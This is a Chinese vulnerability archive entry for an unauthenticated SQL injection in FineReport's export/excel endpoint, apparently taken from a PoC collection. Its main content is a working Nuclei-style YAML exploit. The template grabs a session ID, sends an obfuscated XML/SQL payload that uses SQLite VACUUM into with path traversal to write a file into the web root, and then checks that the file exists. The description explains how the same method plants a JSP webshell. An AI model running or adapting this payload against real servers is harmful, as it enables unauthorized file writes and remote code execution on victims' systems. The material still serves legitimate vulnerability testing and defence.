---
title: 帆软报表 export/excel SQL 注入漏洞
cve: ''
severity: 严重
type: 热点,SQL注入,文件上传
vendor: 帆软
product: 帆软报表
published: '2025-12-17'
poc: Public
language: yaml
source: https://gobysec.net/updates#FineReport
biupoc_url: https://poc.biu.life/ti/JU0e6Fab-OS6y6eRYG4Aqwj_OCvFtc9BE6lhAIY5gmiqaKCWsQfPS7wZ5qaa7-syjuTf3kpVeE3aqWrrtgpJNXhC_7Uk
references:
- https://help.fanruan.com/finereport/doc-view-4833.html
- https://zhuanlan.zhihu.com/p/1984679882719008353
- https://www.cnblogs.com/Domren/articles/19505536
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8/%E5%B8%86%E8%BD%AF%E7%B3%BB%E7%BB%9FReportServer%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AF%BC%E8%87%B4RCE.md
- https://github.com/ibaiw/2024Hvv/blob/main/%E5%B8%86%E8%BD%AFFineReport%E6%8A%A5%E8%A1%A8%20ReportServer%20SQL%E6%B3%A8%E5%85%A5getshell.md
- https://www.reddit.com/r/websecurityresearch/comments/1pvx5mi/%E5%B8%86%E8%BD%AFexportexcel_sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90%E5%8F%8A%E5%A4%8D%E7%8E%B0_analysis_and/
- https://cn-sec.com/archives/3008988.html
- https://www.oscs1024.com/hd/MPS-rsdq-bj4m
---

# 帆软报表 export/excel SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JU0e6Fab-OS6y6eRYG4Aqwj_OCvFtc9BE6lhAIY5gmiqaKCWsQfPS7wZ5qaa7-syjuTf3kpVeE3aqWrrtgpJNXhC_7Uk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：热点,SQL注入,文件上传
- **影响产品**：帆软报表
- **收录日期**：2025-12-17
- **PoC 状态**：Public

## 描述

帆软 FineReport 报表系统在 export/excel 接口存在文件上传漏洞。攻击者可以通过构造恶意的大数据集导出请求，在 LargeDatasetExcelExportJS 组件中注入恶意 SQL 语句。利用 SQLite 数据库的 VACUUM into() 功能结合路径遍历技巧，攻击者能够将包含 JSP WebShell 的恶意内容写入到 Web 可访问目录中。该漏洞无需身份验证即可利用，攻击者通过精心构造的 XML 载荷，在参数中使用 CONCATENATE 函数拼接 SQL 命令来绕过安全检测，最终实现任意文件写入和远程代码执行。

## PoC

```yaml
id: template-id

info:
  name: Template Name
  author: f1733
  severity: info
  description: description
  reference:
    - https://
  tags: tags

http:
  - raw:
      - |
        GET /webroot/ReportServer HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
        viewlets: [{'reportlet':'/'}]
        op: getSessionID

    extractors:
      - type: regex
        part: body
        name: id_upload
        internal: true
        regex:
          - "[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}"

  - raw:
      - |+
        GET /webroot/decision/nx/report/v9/largedataset/export/excel?functionParams=%7b%7d&__parameters__=%7b%7d HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:145.0) Gecko/20100101 Firefox/145.0
        sessionID: {{id_upload}}
        params: %3Cpd%3E%0A+%3CLargeDatasetExcelExportJS+dsName%3D%221%22%3E%0A%3CParameters%3E%3CParameter%3E%0A%3CAttributes+name%3D%22c%22%2F%3E%3CO+t%3D%22Formula%22%3E%3CAttributes%3E%3C%21%5BCDATA%5Bsql%28%27FRDemo%27%2CCONCATENATE%28%22pr%22%2C%22agm%22%2C%22a+wr%22%2C%22i%22%2C%22t%22%2C%22a%22%2C%22ble%22%2C%22_sch%22%2C%22e%22%2C%22ma%3Do%22%2C%22n%22%29%2C1%29-sql%28%27FRDemo%27%2CCONCATENATE%28%22dele%22%2C%22t%22%2C%22e+f%22%2C%22r%22%2C%22o%22%2C%22m+sq%22%2C%22li%22%2C%22t%22%2C%22e_sc%22%2C%22he%22%2C%22ma+w%22%2C%22here%22%2C%22+na%22%2C%22m%22%2C%22e%21%22%2C%22%3D%22%2C%22%27s%22%2C%22ql%22%2C%22ite%22%2C%22_s%22%2C%22ta%22%2C%22t%22%2C%221%27%22%29%2C1%29-sql%28%27FRDemo%27%2CCONCATENATE%28%22an%22%2C%22aly%22%2C%22ze%22%29%2C1%29-sql%28%27FRDemo%27%2CCONCATENATE%28%22re%22%2C%22p%22%2C%22lac%22%2C%22e+i%22%2C%22nto%22%2C%22+s%22%2C%22ql%22%2C%22ite_%22%2C%22st%22%2C%22at%22%2C%221+va%22%2C%22lu%22%2C%22es%28%27%22%2C%22%27%2C%27123%22%2C%22%27%22%2C%22%29%22%29%2C1%29-sql%28%27FRDemo%27%2CCONCATENATE%28%22V%22%2C%22A%22%2C%22C%22%2C%22U%22%2C%22U%22%2C%22M%22%2C%22+i%22%2C%22nt%22%2C%22o%28%27%22%2CENV_HOME%2C%22%2F%22%2C%22.%22%2C%22.%22%2C%22%2F%22%2C%22.%22%2C%22%2F%22%2C%22{{randstr}}%22%2C%22.%22%2C%22t%22%2C%22x%22%2C%22t%22%2C%22%27%29%22%29%2C1%29%5D%5D%3E%3C%2FAttributes%3E%3C%2FO%3E%3C%2FParameter%3E%3C%2FParameters%3E%3C%2FLargeDatasetExcelExportJS%3E%3C%2Fpd%3E
  
  - raw:
      - |
        GET /webroot/{{randstr}}.txt HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "SQLite"

      - type: status
        status:
          - 200
```

独立文件：[`pocs/2025/2025_帆软报表-export-excel-sql-注入漏洞.yaml`](../../pocs/2025/2025_帆软报表-export-excel-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://gobysec.net/updates#FineReport
- https://help.fanruan.com/finereport/doc-view-4833.html
- https://zhuanlan.zhihu.com/p/1984679882719008353
- https://www.cnblogs.com/Domren/articles/19505536
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8/%E5%B8%86%E8%BD%AF%E7%B3%BB%E7%BB%9FReportServer%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AF%BC%E8%87%B4RCE.md
- https://github.com/ibaiw/2024Hvv/blob/main/%E5%B8%86%E8%BD%AFFineReport%E6%8A%A5%E8%A1%A8%20ReportServer%20SQL%E6%B3%A8%E5%85%A5getshell.md
- https://www.reddit.com/r/websecurityresearch/comments/1pvx5mi/%E5%B8%86%E8%BD%AFexportexcel_sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90%E5%8F%8A%E5%A4%8D%E7%8E%B0_analysis_and/
- https://cn-sec.com/archives/3008988.html
- https://www.oscs1024.com/hd/MPS-rsdq-bj4m
